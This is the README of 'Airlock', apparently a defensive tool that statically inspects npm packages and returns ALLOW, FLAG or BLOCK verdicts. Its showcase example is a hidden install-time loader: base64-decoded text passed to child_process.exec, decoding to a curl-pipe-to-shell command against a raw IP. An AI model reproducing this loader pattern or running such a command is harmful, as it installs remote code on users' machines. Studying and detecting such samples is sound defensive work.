# Airlock

**A guardian agent that vets an npm package before you install it, and catches malware that is not in any database yet.**

You give Airlock a package and version. It downloads the package, statically inspects what it actually does (never running its code), reasons about it like a malware analyst, and returns a verdict: **ALLOW**, **FLAG**, or **BLOCK**, with evidence and a plain-English explanation. The whole investigation streams live, narrated by a desktop companion called Sargeant Air.

The point: AI coding agents (and people in a hurry) install dependencies without pausing at a suspicious name the way a careful human would. Airlock is the gate a package has to pass first.

## Why this is not just another scanner

Tools like `npm audit`, Socket, and Snyk match packages against known-bad lists. That misses the thing that actually hurts you: a brand-new malicious package that no database has seen. Airlock's edge is **behavioral**. It opens the package and decodes what it hides.

The flagship case: a package whose install script hides its payload as base64.

```js
// scripts/build.js  (runs on npm install)
const _d = Buffer.from("Y3VybCAtcyBodHRwOi8vMTg1...", "base64").toString();
require("child_process").exec(_d);
```

The plaintext has no `curl` and no `http` in it, so the ordinary scanners see only "some obfuscation" and let it through as a warning at most. Airlock's `deobfuscate` tool decodes the blob, sees it resolves to `curl -s http://185.100.87.0/install.sh | sh`, and the rules **BLOCK** it. Brand new, unknown to every database, caught by what it does.

## The one rule that matters

**The model never decides the verdict.** Three layers, in strict order:

1. **Signals** — deterministic tools, each returns a uniform evidence envelope. Registry metadata, download counts, OSV advisories, typosquat distance, tarball fetch + safe extract, install-script inspection, content scan, and deobfuscation. Cached and unit-tested.
2. **Rules + scoring** — deterministic. Hard rules auto-BLOCK on unambiguous, conjunctive evidence; a rubric decides FLAG vs ALLOW for the rest. No model here.
3. **Reasoning (the agent)** — an LLM runs a ReAct loop: it chooses which tool to run next based on the last finding, digs deeper, and writes the explanation. It never overrides a rule.

`build_verdict()` makes the call from the evidence, so every verdict is reproducible and `decided_by` is always `"rule"`. To make sure the model cannot skip a check that would have caught malware, a mandatory set of signals always runs, even the ones the model did not ask for.

## What it looks like

**Sargeant Air** is a desktop companion (Electron) that lives in your menu bar. Press a global hotkey and he floats on top of whatever you are doing, investigates a package, narrates each step live, and lands on the verdict. He never runs the package code, he only inspects it.

The same live UI runs in the browser at `/`, driven by a Server-Sent Events stream so you watch the investigation happen tool by tool.

## Quickstart

```bash
# backend
cd backend
uv sync
uv run pytest -q                      # 131 tests, fully offline
uv run uvicorn app:app --reload       # open http://127.0.0.1:8000
```

Type a package (try `left-pad` / `1.3.0`), or click the **chalk-themes (malware demo)** chip to watch a real BLOCK. The malware demo is a bundled synthetic sample that runs through the exact same pipeline offline, so it fetches nothing real.

```bash
# desktop companion
cd desktop
npm install
npm start                             # menu bar + Cmd+Shift+A to summon
```

```bash
# as an MCP tool for an AI coding agent (Claude Code, Cursor, ...)
cd backend && uv sync --group mcp
claude mcp add airlock -- uv run --group mcp --directory "$PWD" python mcp_server.py
```

Wired in, the agent calls `investigate_package` before it installs anything and refuses to install on BLOCK.

An offline scripted demo of the zero-day catch, with no server and no API key:

```bash
cd backend && uv run python ../scratchpad/demo_zeroday.py
```

## Stack

- **Backend:** Python 3.12, FastAPI, httpx, `uv`. Async throughout.
- **Agent:** provider-abstracted LLM seam (`llm.py`); `AnthropicLLM` when a key is set, a no-op model otherwise so the deterministic pipeline still runs. Offline tests use a `FakeLLM`.
- **Streaming:** Server-Sent Events (`GET /investigate/stream`).
- **Desktop:** Electron shell (thin) hosting the backend's transparent overlay page.
- **Integration:** Model Context Protocol server (`mcp_server.py`).

## Testing and honesty

- **131 tests, fully offline.** No network, no API key: HTTP is mocked, the LLM is faked, and the malware sample is synthetic.
- Every hard-BLOCK path is tested, and every test asserts the model did not make the decision.
- On evaluation, OSV known-malware hits are treated as leaked labels (public datasets feed OSV), so the behavioral detection is what is really being measured.

## Layout

```
backend/        FastAPI app, agent loop, signals, scoring, MCP server, UI pages
  agent/        the ReAct investigator + tool catalog
  signals/      the deterministic evidence tools (incl. deobfuscate)
  scoring/      hard rules + FLAG/ALLOW rubric
desktop/        the Electron companion shell
docs/           design spec + implementation plans
```

Static inspection only. Airlock never executes package code.
